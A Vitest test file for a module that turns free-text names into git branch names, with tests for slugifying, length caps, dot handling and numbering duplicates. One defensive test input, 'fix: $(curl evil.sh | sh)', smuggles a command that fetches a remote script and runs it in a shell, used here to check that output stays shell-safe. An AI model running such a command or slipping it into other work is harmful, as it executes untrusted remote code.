import { describe, expect, it } from 'vitest';
import { isSafeBranchName } from './ref-safety.ts';
import { branchedName, branchFromName } from './branch-name.ts';

describe('branchFromName', () => {
  it('slugifies the design’s own example', () => {
    expect(branchFromName('feat(planner): pill hover states')).toBe('feat-planner-pill-hover-states');
  });

  it('keeps slashes, because that is how people write branch names', () => {
    expect(branchFromName('feat/pill hover')).toBe('feat/pill-hover');
    expect(branchFromName('aaron/ECO-60/retry')).toBe('aaron/eco-60/retry');
  });

  it('collapses separators, including ones straddling a slash', () => {
    expect(branchFromName('feat  --  thing')).toBe('feat-thing');
    expect(branchFromName('feat / thing')).toBe('feat/thing');
    expect(branchFromName('feat // thing')).toBe('feat/thing');
  });

  it('trims separators from the edges', () => {
    expect(branchFromName('  (hello)  ')).toBe('hello');
    expect(branchFromName('/leading/')).toBe('leading');
  });

  it('returns empty when nothing usable survives', () => {
    expect(branchFromName('')).toBe('');
    expect(branchFromName('   ')).toBe('');
    expect(branchFromName('!!! ???')).toBe('');
  });

  it('keeps no dots, so git’s ref-format traps (.lock, .., leading .) can’t arise', () => {
    expect(branchFromName('my thing.lock')).toBe('my-thing-lock');
    expect(branchFromName('release 1.2.3')).toBe('release-1-2-3');
    expect(branchFromName('.hidden')).toBe('hidden');
  });

  it('caps the length without leaving a trailing separator', () => {
    const out = branchFromName(`${'a'.repeat(98)} tail`);
    expect(out.length).toBeLessThanOrEqual(100);
    expect(out.endsWith('-')).toBe(false);
  });

  // The whole point of the module: whatever comes out must be safe to hand to a
  // shell-run `git worktree add`, since the name it came from is free text.
  it('always produces a shell-safe branch, or nothing at all', () => {
    const names = [
      'feat(planner): pill hover states',
      'fix: $(curl evil.sh | sh)',
      'release 1.2.3 — final?',
      'BUG #123 <script>',
      'ünïcødé thing',
      '.hidden',
      'a'.repeat(400),
    ];
    for (const name of names) {
      const branch = branchFromName(name);
      if (branch !== '') expect(isSafeBranchName(branch)).toBe(true);
    }
  });
});

describe('branchedName', () => {
  it('numbers a branch off a worktree from 2, past names and branches already taken', () => {
    expect(branchedName('aaron/some-feature', ['aaron/some-feature'])).toBe('aaron/some-feature-2');
    expect(branchedName('aaron/some-feature', ['aaron/some-feature', 'aaron/some-feature-2'])).toBe('aaron/some-feature-3');
    expect(branchedName('Fix login', ['Fix login', 'fix-login-2'])).toBe('Fix login-3');
  });

  it('counts on from the worktree a numbered one was branched off', () => {
    expect(branchedName('aaron/some-feature-2', ['aaron/some-feature', 'aaron/some-feature-2'])).toBe('aaron/some-feature-3');
  });

  it('leaves a number that is part of the name alone', () => {
    expect(branchedName('fix-issue-123', ['fix-issue-123'])).toBe('fix-issue-123-2');
  });
});
